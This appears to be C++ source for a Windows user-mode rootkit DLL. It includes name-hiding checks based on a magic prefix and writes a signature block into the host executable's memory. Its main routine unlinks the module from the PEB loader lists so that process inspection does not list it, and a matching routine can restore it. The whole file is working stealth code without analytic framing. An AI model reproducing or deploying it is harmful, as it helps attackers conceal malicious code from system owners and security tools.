#include "pch.h"
#include "requirements.h"
#include <intrin.h>

BOOL CheckPrefix(PCWSTR src) {
    if (!src) return FALSE;
    size_t n = wcslen(MAGIC_PREFIX);
    return _wcsnicmp(src, MAGIC_PREFIX, n) == 0;
}

BOOL IsHiddenName(PCWSTR name) {
    if (!name) return FALSE;
    if (_wcsicmp(name, HIDE_LEAF) == 0) return TRUE;
    return PolicyHiddenLeaf(name);
}

BOOL IsMainHeaderPresent() {
    HMODULE main = GetModuleHandleW(nullptr);
    if (!main) return FALSE;
    __try {
        return *(volatile ULONGLONG*)((BYTE*)main + RK_HEADER_OFFSET) == RK_HEADER_SIG;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

static BYTE* g_headerPtr = nullptr;

void WriteMainModuleHeader(HMODULE self) {
    HMODULE main = GetModuleHandleW(nullptr);
    if (!main || !self) return;
    BYTE* p = (BYTE*)main + RK_HEADER_OFFSET;
    g_headerPtr = p;
    FARPROC unloadProc = GetProcAddress(self, "RkUnload");
    DWORD unloadRva = 0;
    if (unloadProc) {
        ULONG_PTR pv = (ULONG_PTR)unloadProc;
        ULONG_PTR base = (ULONG_PTR)self;
        if (pv > base && pv - base < 0x1000000ULL) unloadRva = (DWORD)(pv - base);
    }
    DWORD old = 0;
    if (VirtualProtect(p, RK_HEADER_SIZE, PAGE_READWRITE, &old)) {
        *(volatile ULONGLONG*)p = RK_HEADER_SIG;
        *(volatile HMODULE*)(p + 8) = self;
        *(volatile DWORD*)(p + 16) = unloadRva;
        VirtualProtect(p, RK_HEADER_SIZE, old, &old);
        FlushInstructionCache(GetCurrentProcess(), p, RK_HEADER_SIZE);
    }
}

void ClearMainModuleHeader() {
    BYTE* p = g_headerPtr;
    if (!p) {
        HMODULE main = GetModuleHandleW(nullptr);
        if (!main) return;
        p = (BYTE*)main + RK_HEADER_OFFSET;
    }
    __try {
        if (*(volatile ULONGLONG*)p != RK_HEADER_SIG) return;
        DWORD old = 0;
        if (VirtualProtect(p, RK_HEADER_SIZE, PAGE_READWRITE, &old)) {
            memset(p, 0, RK_HEADER_SIZE);
            VirtualProtect(p, RK_HEADER_SIZE, old, &old);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
    }
}

typedef struct _RK_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} RK_LDR_DATA_TABLE_ENTRY, *PRK_LDR_DATA_TABLE_ENTRY;

typedef struct _RK_PEB_LDR_DATA {
    ULONG Length;
    BOOLEAN Initialized;
    PVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
} RK_PEB_LDR_DATA, *PRK_PEB_LDR_DATA;

typedef struct _RK_PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PRK_PEB_LDR_DATA Ldr;
} RK_PEB, *PRK_PEB;

static void RemoveListEntry(LIST_ENTRY* e) {
    e->Blink->Flink = e->Flink;
    e->Flink->Blink = e->Blink;
}

static void InsertListTail(LIST_ENTRY* head, LIST_ENTRY* e) {
    e->Flink = head;
    e->Blink = head->Blink;
    head->Blink->Flink = e;
    head->Blink = e;
}

static PRK_LDR_DATA_TABLE_ENTRY g_hiddenEntry = nullptr;

void HideModuleFromPeb(HMODULE self) {
    if (!self) return;
#if defined(_M_X64)
    PRK_PEB peb = (PRK_PEB)__readgsqword(0x60);
#else
    PRK_PEB peb = (PRK_PEB)__readfsdword(0x30);
#endif
    if (!peb || !peb->Ldr) return;
    LIST_ENTRY* head = &peb->Ldr->InLoadOrderModuleList;
    for (LIST_ENTRY* link = head->Flink; link != head; link = link->Flink) {
        PRK_LDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(link, RK_LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
        if (entry->DllBase != self) continue;
        RemoveListEntry(&entry->InLoadOrderLinks);
        RemoveListEntry(&entry->InMemoryOrderLinks);
        RemoveListEntry(&entry->InInitializationOrderLinks);
        g_hiddenEntry = entry;
        return;
    }
}

void RestoreModuleInPeb() {
    if (!g_hiddenEntry) return;
#if defined(_M_X64)
    PRK_PEB peb = (PRK_PEB)__readgsqword(0x60);
#else
    PRK_PEB peb = (PRK_PEB)__readfsdword(0x30);
#endif
    if (!peb || !peb->Ldr) return;
    PRK_LDR_DATA_TABLE_ENTRY entry = g_hiddenEntry;
    InsertListTail(&peb->Ldr->InLoadOrderModuleList, &entry->InLoadOrderLinks);
    InsertListTail(&peb->Ldr->InMemoryOrderModuleList, &entry->InMemoryOrderLinks);
    InsertListTail(&peb->Ldr->InInitializationOrderModuleList, &entry->InInitializationOrderLinks);
    g_hiddenEntry = nullptr;
}
